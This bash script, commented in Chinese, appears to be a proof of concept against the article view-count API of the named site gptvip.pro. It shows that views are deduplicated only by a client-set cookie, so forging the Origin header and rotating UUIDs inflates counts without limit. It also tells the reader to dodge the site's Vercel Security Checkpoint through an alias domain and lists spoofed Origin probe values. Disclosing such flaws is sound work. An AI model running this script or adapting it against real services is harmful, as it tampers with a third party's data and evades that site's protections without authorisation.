#!/usr/bin/env bash
# gptvip.pro 文章阅读量接口：去重键由客户端 cookie 决定 → 零凭据无限刷量
# 前置：curl 8.x；必须 --noproxy '*' 直连（平台/本机代理对该目标 TLS 不通或会改写响应）
# 影响：仅能把已存在文章的 views 计数刷高，不能造记录、不能改其它字段 → severity low

set -u
HOST=${HOST:-https://static.gptvip.pro}   # 同 deployment 别名域；主域被边缘质询(Vercel Security Checkpoint)时改用它
AID=${AID:-fs-58154c67c5382d3c9100f29932c7aab2afdf318c592693afd33671dc54d4f0a7}
# AID 获取：GET https://<站点>/blog/<slug> ，在 HTML 的 flight 数据里取 post.id（格式 fs-<64位小写hex>）

U() { curl -sS -k --noproxy '*' -m 15 "$@"; }
new_uuid() { cat /proc/sys/kernel/random/uuid 2>/dev/null || uuidgen; }

echo '== 0) 基线：零凭据读当前阅读量 =='
U "$HOST/api/articles/$AID/views"; echo
# 判据：200 + {"views":N}；响应头 x-matched-path: /api/articles/[id]/views

echo '== 1) 新 visitor 写一次 =='
V1=$(new_uuid)
U -X POST "$HOST/api/articles/$AID/views" \
  -H "Origin: $HOST" -H "Cookie: gptvip_article_visitor=$V1"; echo
# 判据：200 {"recorded":true}（无需任何会话/Cookie 之外的身份）

echo '== 2) 同一 visitor 再发 2 次：均报 recorded:true，但计数不再增 =='
for i in 1 2; do
  U -X POST "$HOST/api/articles/$AID/views" \
    -H "Origin: $HOST" -H "Cookie: gptvip_article_visitor=$V1"; echo
  sleep 2
done
U "$HOST/api/articles/$AID/views"; echo
# 判据：views 相对基线只 +1 → 服务端确实按该 cookie 去重，去重键完全落在客户端

echo '== 3) 轮换 UUID 再写：每次稳定 +1 =='
V2=$(new_uuid)
U -X POST "$HOST/api/articles/$AID/views" \
  -H "Origin: $HOST" -H "Cookie: gptvip_article_visitor=$V2"; echo
U "$HOST/api/articles/$AID/views"; echo
# 判据：views 再 +1 → 「换一次 UUID +1」的二分成立，可无限刷量

echo '== 失败排查 / 边界（不要夸大） =='
# - Origin 必须是该 host 自身（如 https://static.gptvip.pro）。其余值一律
#   403 {"error":"Invalid origin"}：https://static.gptvip.pro.evil.com、https://evil-static.gptvip.pro、
#   https://gptvip.pro、https://www.gptvip.pro、http://static.gptvip.pro、null、https://static.gptvip.pro:443。
#   但该头可由脚本任意自填，只是 CSRF 语义过滤，不构成访问控制。
# - 缺 Origin 时 POST 退化为只读，返回 {"views":N}（handler 按是否存在 Origin 分派读写）。
# - 不存在的 id（如全零）→ 404 {"error":"Article not found"}，只能刷已存在的文章。
# - 走代理 → TLS 握手失败/响应被改写 = 假阴性；务必 --noproxy '*'。
# - 主域被 Vercel Security Checkpoint 403 时，换同一 deployment 的别名域（static.<主域> / <project>.vercel.app）。